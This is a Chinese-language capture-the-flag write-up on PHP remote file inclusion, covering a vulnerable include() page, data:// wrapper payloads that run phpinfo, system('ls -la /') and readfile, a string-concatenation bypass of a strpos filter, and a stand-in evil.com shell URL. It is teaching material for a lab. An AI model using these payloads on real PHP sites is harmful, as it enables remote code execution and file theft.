# 远程包含（RFI）

- **原理**：`include` 的参数被用户控制，且 `allow_url_include=On`，即可包含远程 URL 或 PHP 伪协议；用 `data://` 伪协议直接把 PHP 代码塞在 URL 里执行，无需真正架设远程服务器。
- **条件**：`allow_url_fopen=On`、`allow_url_include=On`；`file` 参数直接传入 `include`。
- **适用场景**：页面提示 `i don't have shell, how to get flag?`，只有一个文件包含参数，需要执行任意 PHP 代码读取 flag。

## 题目信息

- **分类**：Web → 文件包含 → 远程包含（RFI）
- **目标**：利用 include 的远程文件包含，执行任意 PHP 代码读取 `/flag`。

## 审题：源码直接给出

首页无参数时 `highlight_file` 显示源码：

```php
<?php
error_reporting(0);
if (isset($_GET['file'])) {
    if (!strpos($_GET["file"], "flag")) {
        include $_GET["file"];      // ← 把 file 参数直接 include
    } else {
        echo "Hacker!!!";
    }
} else {
    highlight_file(__FILE__);
}
?>
<hr>
i don't have shell, how to get flag?<br>
<a href="phpinfo.php">phpinfo</a>
```

关键点：

1. 参数名 `file`，值被直接传给 `include`；
2. 过滤：`!strpos($file, "flag")` —— 参数里出现 `flag` 就被拦（`Hacker!!!`）；
3. `phpinfo.php` 里显示 `allow_url_include: On` —— 允许包含远程 URL / PHP 伪协议，这是远程包含题的前提。

## 漏洞原理

### 1. 远程文件包含（RFI）

`include` 的参数如果可控，且 `allow_url_include=On`，就能包含：

- 远程 URL：`http://evil.com/shell.txt`（里面写 PHP 代码，被当作 PHP 执行）；
- PHP 伪协议：`data://text/plain,<?php ...?>` —— 直接把 PHP 代码塞在 URL 里执行；
- `php://filter/read=convert.base64-encode/resource=xxx` —— 读取文件源码（base64 编码后回显）；
- `php://input` —— 从 POST body 读 PHP 代码。

本题不需要真的架一台远程服务器，用 `data://` 伪协议就能直接执行任意 PHP。

### 2. 绕过 strpos 过滤

过滤是 `!strpos($file, "flag")`，只要 URL 中出现字面 `flag` 就被拒。两个绕过角度：

- PHP 代码里用字符串拼接：要读 `/flag`，写成 `"/"."fl"."ag"`，这样 URL 里没有连续的 `flag` 四个字母；
- strpos 的 0 陷阱：如果 `flag` 出现在参数开头（`strpos` 返回 `0`），`!0` 为真反而通过——但本题用拼接更通用。

## 解题步骤

### 1. 确认伪协议可用

访问 `phpinfo.php`，确认：

- `allow_url_fopen`：On
- `allow_url_include`：On

### 2. 用 data:// 执行 PHP（验证）

地址栏输入：

```
?file=data://text/plain,<?php phpinfo();?>
```

页面输出 phpinfo 页面 → 说明 `data://` 伪协议能执行 PHP 代码。

### 3. 执行命令，定位 flag

用 `system` 列目录，确认 flag 位置：

```
?file=data://text/plain,<?php system("ls -la /"); ?>
```

根目录有 `-rw-r--r-- 1 root root 33 ... flag`。环境变量里有个 `FLAG=not_flag` 是诱饵，别被它骗了。

### 4. 读取 flag（绕过过滤）

直接写 `/flag` 会含字面 `flag` 被拦，用 PHP 字符串拼接绕过：

```
?file=data://text/plain,<?php $p="/"."fl"."ag"; readfile($p); ?>
```

页面回显 `ctfhub{...}`，flag 到手。

## payload 速查

```text
# 验证伪协议
?file=data://text/plain,<?php phpinfo();?>

# 列根目录
?file=data://text/plain,<?php system("ls -la /"); ?>

# 读 flag（拼接绕过过滤）
?file=data://text/plain,<?php $p="/"."fl"."ag"; readfile($p); ?>
```

浏览器地址栏里的 `<`、`>`、`?`、`"` 等特殊字符建议做 URL 编码（或用 HackBar / Burp 发送），手动粘贴时大部分浏览器会自动编码。

## 避坑总结

1. **过滤的是 URL 参数里的字面 `flag`**：不是文件本身。用 `"/"."fl"."ag"` 拼接即可绕过，PHP 执行时拼回 `/flag`。
2. **`FLAG=not_flag` 是假 flag**：env 里的这个值故意迷惑人，真 flag 在 `/flag` 文件。
3. **不需要真的架远程服务器**：`allow_url_include=On` 时，`data://` 伪协议就能执行任意 PHP，比搭服务器方便得多。
4. **strpos 返回 0 的陷阱**：PHP 过滤绕过的经典知识点——`strpos("flag...", "flag")` 返回 `0`，而 `!0 == true`，若 `flag` 在参数开头反而能通过。本题用拼接法更稳妥。
5. **`php://filter` 可读源码**：若想看某文件源码，用 `php://filter/read=convert.base64-encode/resource=文件名`，回显 base64 再解码。

- **Flag**：`________`
